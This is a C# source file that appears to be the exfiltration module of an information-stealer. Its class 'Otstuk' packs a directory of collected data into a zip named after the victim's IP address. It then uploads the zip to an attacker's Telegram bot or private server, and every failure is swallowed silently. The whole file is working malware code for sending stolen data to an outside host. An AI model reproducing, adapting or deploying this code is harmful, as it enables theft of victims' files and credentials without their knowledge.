using System.IO.Compression;
using System.IO;
using System.Threading.Tasks;
using System;

namespace SHARP
{
    internal class Otstuk
    {

        public static async Task Run(OMethod.OMethods method)
        {
            try
            {
                if (method == OMethod.OMethods.TelegramBot) await TelegramOtstuk();
                if (method == OMethod.OMethods.MyPrivateServer) await OtstukToServer(Config.myPrivateServer);
            }
            catch { return; }
        }
        private static string BuildUrl(OMethod.OMethods method)
        {
            if (method == OMethod.OMethods.TelegramBot)
            {
                return string.Concat(new string[] { Config.ApiUrl, Config.token, "/sendDocument?chat_id=", Config.id, "&caption=" + SenderAPI.Caption(), "&parse_mode=HTML" });
            }

            if (method == OMethod.OMethods.MyPrivateServer)
            {
                return Config.myPrivateServer;
            }

            return "";
        }
        private static async Task TelegramOtstuk()
        {
            try 
            {
                string zipArchiveName = $"{Help.IP}.zip";
                string sourceDirectory = Help.ExploitDir;
                string targetDirectory = Help.dir;
                await CreateZipArchive(sourceDirectory, targetDirectory, zipArchiveName);
                string zipArchivePath = Path.Combine(targetDirectory, zipArchiveName);
                string LOG = Path.GetFileName(zipArchivePath);
                byte[] file = File.ReadAllBytes(zipArchivePath);
                string secretapi = "gggf980fd98f98fd980fd890f98f09f08fd980fd909uitu94U098089U4TJ908ERGJ098R089GAR09G90ADRG098AR089GR908GAD90RG";
                await SenderAPI.TGotstuk(file, LOG, "application/x-ms-dos-executable", BuildUrl(OMethod.OMethods.TelegramBot), secretapi);
            }
            catch { return;  }
        }


        private static async Task OtstukToServer(string url)
        {
            try
            {
            string zipArchiveName = $"{Help.IP}.zip";
            string sourceDirectory = Help.ExploitDir;
            string targetDirectory = Help.dir;
            await CreateZipArchive(sourceDirectory, targetDirectory, zipArchiveName);
            string zipArchivePath = Path.Combine(targetDirectory, zipArchiveName);
            string LOG = Path.GetFileName(zipArchivePath);
            byte[] file = File.ReadAllBytes(zipArchivePath);
            await SenderAPI.MyPrivateServerOtstuk(url, LOG, file);
            }
            catch { return; }
        }


        public static async Task CreateZipArchive(string sourceDirectory, string targetDirectory, string zipFileName)
        {
            try
            {
                if (!Directory.Exists(sourceDirectory))
                {
                    Console.WriteLine("Указанная папка не существует.");
                    return;
                }

                if (!Directory.Exists(targetDirectory))
                {
                    Directory.CreateDirectory(targetDirectory);
                }

                string zipPath = Path.Combine(targetDirectory, zipFileName);

                if (File.Exists(zipPath))
                {
                    Console.WriteLine("Файл с таким именем уже существует.");
                    return;
                }

                using (FileStream zipToOpen = new FileStream(zipPath, FileMode.Create))
                {
                    using (ZipArchive archive = new ZipArchive(zipToOpen, ZipArchiveMode.Create, true))
                    {
                        DirectoryInfo di = new DirectoryInfo(sourceDirectory);
                        foreach (var file in di.GetFiles("*.*", SearchOption.AllDirectories))
                        {
                            string entryName = file.FullName.Substring(sourceDirectory.Length + 1);
                            ZipArchiveEntry entry = archive.CreateEntry(entryName, CompressionLevel.Optimal);
                            using (FileStream fs = new FileStream(file.FullName, FileMode.Open))
                            {
                                using (Stream es = entry.Open())
                                {
                                    fs.CopyTo(es);
                                }
                            }
                        }
                    }
                }

                Console.WriteLine($"Архив {zipFileName} успешно создан в папке {targetDirectory}");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Ошибка при создании архива: {ex.Message}");
            }
        }
    }
}
